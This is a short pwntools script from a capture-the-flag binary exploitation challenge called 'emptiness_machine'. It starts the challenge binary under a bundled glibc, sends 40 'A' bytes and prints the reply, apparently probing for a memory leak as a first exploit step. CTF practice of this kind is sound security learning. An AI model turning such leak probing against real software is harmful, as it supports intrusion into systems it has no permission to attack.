import sys
from pwn import *

context.binary = elf = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/the_emptiness_machine', checksec=False)
libc = ELF('/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/libc.so.6', checksec=False)

loader = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc/ld-linux-x86-64.so.2'
libc_dir = '/home/kaizo/challenges/pwn/cyber-apocalypse-ctf/emptiness_machine/glibc'

def start_process():
    return process([loader, '--library-path', libc_dir, elf.path])

p = start_process()

# Read initial banner
output1 = p.recvuntil(b": ") # or recv output
print("Initial output received:")
print(repr(output1))

# Let's send a 40-character string to stdout
# Note: scanf("%40s") cannot contain whitespace (space, newline, tab, \x0b, \x0c, \x0d).
payload1 = b"A" * 40
p.sendline(payload1)

try:
    leak_data = p.recv(timeout=2)
    print("Leak data received:")
    print(repr(leak_data))
    print(hex(len(leak_data)))
except Exception as e:
    print("Error receiving leak:", e)

p.close()
